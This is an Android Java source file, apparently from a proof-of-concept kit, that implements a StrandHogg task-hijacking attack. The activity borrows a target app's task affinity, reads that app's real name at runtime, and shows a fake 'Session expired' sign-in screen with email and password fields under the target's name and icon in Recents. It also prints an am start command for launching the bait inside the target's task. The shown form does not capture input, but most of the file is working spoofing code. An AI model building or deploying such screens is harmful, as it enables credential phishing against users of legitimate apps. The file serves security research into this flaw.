package dev.tapkit;

import android.app.Activity;
import android.content.Intent;
import android.content.pm.ApplicationInfo;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.os.Bundle;
import android.util.Log;
import android.view.Gravity;
import android.widget.Button;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.TextView;

/**
 * Hijack de tarefa (StrandHogg).
 *
 * Esta activity declara, no manifesto, a MESMA taskAffinity do alvo escolhido
 * no build. Quando lancada com a tarefa do alvo ja existente, o sistema a
 * coloca na pilha daquele aplicativo: a janela aparece dentro do contexto
 * visual do alvo, e o Recentes mostra um cartao so', rotulado com o nome e o
 * icone do alvo, contendo esta tela.
 *
 * Duas telas:
 *  - controle: mostra a afinidade embutida e o botao que dispara o cenario;
 *  - isca: o formulario que o usuario ve no cartao do Recentes. O cabecalho
 *    usa o rotulo real do alvo, lido em runtime, que e' o que um atacante
 *    faria com a afinidade emprestada.
 *
 * A afinidade e' atributo de manifesto e nao pode ser trocada em runtime, por
 * isso o gerenciador mostra o comando de build por alvo.
 */
public class HijackActivity extends Activity {

    private static final String TAG = "POC-HIJACK";

    private String afinidade = "";
    private String rotuloAlvo = "";
    private boolean iscaVisivel = false;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        try {
            afinidade = getPackageManager()
                    .getActivityInfo(getComponentName(), 0)
                    .taskAffinity;
        } catch (Exception e) {
            Log.e(TAG, "sem taskAffinity: " + e.getMessage());
        }
        if (afinidade == null) {
            afinidade = "";
        }
        rotuloAlvo = rotuloDe(afinidade);

        // relancado com a tarefa do alvo ja' existente: e' o caso de ataque.
        // Aqui o sistema entregou esta janela dentro da pilha do alvo, entao
        // a isca entra direto, sem tela de controle.
        if (getIntent().getBooleanExtra("isca", false)) {
            mostrarIsca();
        } else {
            mostrarControle();
        }
        Log.i(TAG, "activity iniciada; taskAffinity=" + afinidade
                + "; tarefa=" + getTaskId());
    }

    /** Rotulo do app alvo, como o usuario o ve no launcher. */
    private String rotuloDe(String pkg) {
        if (pkg.isEmpty()) {
            return "the target app";
        }
        try {
            ApplicationInfo ai = getPackageManager()
                    .getApplicationInfo(pkg, 0);
            return String.valueOf(getPackageManager().getApplicationLabel(ai));
        } catch (Exception e) {
            return pkg;
        }
    }

    // ---------------------------------------------------------------- controle

    private void mostrarControle() {
        iscaVisivel = false;

        LinearLayout raiz = new LinearLayout(this);
        raiz.setOrientation(LinearLayout.VERTICAL);
        raiz.setPadding(dp(36), dp(36), dp(36), dp(36));
        raiz.setBackgroundColor(Color.parseColor("#0B1220"));

        TextView t = new TextView(this);
        t.setTextSize(13);
        t.setTextColor(Color.parseColor("#8DA0B8"));
        t.setText("TASK HIJACK\n\n"
                + "Affinity baked into the build\n" + afinidade + "\n\n"
                + "Show the bait, press Home, open Recents. The card carries "
                + "the target's name and icon because this task has the target's "
                + "affinity, and the form inside is this window.\n\n"
                + "To put the kit inside the target's own task instead, open the "
                + "target first and then relaunch with:\n"
                + "  am start -n dev.tapkit/.HijackActivity --ez isca true\n\n"
                + "Empty affinity means this build has no target.");
        raiz.addView(t);

        Button abrir = new Button(this);
        abrir.setText("Open the target app first (optional)");
        abrir.setOnClickListener(v -> abrirAlvo());
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.topMargin = dp(28);
        raiz.addView(abrir, lp);

        Button ver = new Button(this);
        ver.setText("Show the bait screen");
        ver.setOnClickListener(v -> mostrarIsca());
        raiz.addView(ver);

        setContentView(raiz);
    }

    /**
     * So' cria a tarefa do alvo. Nao traz a isca por cima: quem volta a ser a
     * primeira janela da tarefa e' o proprio alvo, e o kit fica atras. O
     * operador lanca o kit de novo depois, e e' esse segundo lancamento que
     * entra na tarefa do alvo e mostra a isca.
     */
    private void abrirAlvo() {
        Intent i = getPackageManager().getLaunchIntentForPackage(afinidade);
        if (i == null) {
            Log.w(TAG, "no launcher activity for " + afinidade);
            return;
        }
        startActivity(i);
    }

    // ------------------------------------------------------------------- isca

    /**
     * A tela que fica dentro do cartao do Recentes. Nao tem botao de controle:
     * e' a isca, e o cartao do sistema a rotula com o nome e o icone do alvo.
     */
    private void mostrarIsca() {
        if (iscaVisivel) {
            return;
        }
        iscaVisivel = true;

        FrameLayout fundo = new FrameLayout(this);
        fundo.setBackgroundColor(Color.parseColor("#0D1420"));

        LinearLayout coluna = new LinearLayout(this);
        coluna.setOrientation(LinearLayout.VERTICAL);
        coluna.setPadding(dp(28), dp(64), dp(28), dp(40));

        // cabecalho: o nome do alvo, lido em runtime
        TextView marca = new TextView(this);
        marca.setText(rotuloAlvo);
        marca.setTextColor(Color.WHITE);
        marca.setTextSize(20);
        marca.setTypeface(Typeface.DEFAULT_BOLD);
        marca.setGravity(Gravity.CENTER_HORIZONTAL);
        coluna.addView(marca);

        TextView selo = new TextView(this);
        selo.setText("SECURE SIGN-IN");
        selo.setTextColor(Color.parseColor("#7C8AA0"));
        selo.setTextSize(11);
        selo.setLetterSpacing(0.18f);
        selo.setGravity(Gravity.CENTER_HORIZONTAL);
        selo.setPadding(0, dp(6), 0, dp(44));
        coluna.addView(selo);

        TextView titulo = new TextView(this);
        titulo.setText("Session expired");
        titulo.setTextColor(Color.WHITE);
        titulo.setTextSize(26);
        titulo.setTypeface(Typeface.DEFAULT_BOLD);
        coluna.addView(titulo);

        TextView corpo = new TextView(this);
        corpo.setText("For your security, sign in again to continue "
                + "where you left off.");
        corpo.setTextColor(Color.parseColor("#9FAEC4"));
        corpo.setTextSize(15);
        corpo.setPadding(0, dp(8), 0, dp(30));
        coluna.addView(corpo);

        coluna.addView(campo("Email or document", false));
        coluna.addView(campo("Password", true));

        TextView acao = new TextView(this);
        acao.setText("SIGN IN");
        acao.setTextColor(Color.WHITE);
        acao.setTextSize(16);
        acao.setTypeface(Typeface.DEFAULT_BOLD);
        acao.setGravity(Gravity.CENTER);
        acao.setPadding(0, dp(18), 0, dp(18));
        GradientDrawable botao = new GradientDrawable();
        botao.setColor(Color.parseColor("#D93A3A"));
        botao.setCornerRadius(dp(12));
        acao.setBackground(botao);
        LinearLayout.LayoutParams lpAcao = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lpAcao.topMargin = dp(26);
        coluna.addView(acao, lpAcao);

        TextView link = new TextView(this);
        link.setText("Forgot your password?");
        link.setTextColor(Color.parseColor("#6E9CC4"));
        link.setTextSize(14);
        link.setGravity(Gravity.CENTER_HORIZONTAL);
        link.setPadding(0, dp(22), 0, 0);
        coluna.addView(link);

        fundo.addView(coluna, new FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.MATCH_PARENT,
                FrameLayout.LayoutParams.WRAP_CONTENT,
                Gravity.TOP));
        setContentView(fundo);
        Log.i(TAG, "bait screen shown under " + rotuloAlvo);
    }

    private TextView campo(String rotulo, boolean senha) {
        TextView v = new TextView(this);
        v.setText(rotulo);
        v.setTextColor(Color.parseColor("#8C97A8"));
        v.setTextSize(16);
        v.setPadding(dp(16), dp(18), dp(16), dp(18));
        GradientDrawable caixa = new GradientDrawable();
        caixa.setColor(Color.parseColor("#101A28"));
        caixa.setCornerRadius(dp(12));
        caixa.setStroke(dp(1), Color.parseColor("#3D4A5E"));
        v.setBackground(caixa);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.topMargin = dp(senha ? 14 : 0);
        v.setLayoutParams(lp);
        return v;
    }

    private int dp(int v) {
        return Math.round(v * getResources().getDisplayMetrics().density);
    }
}
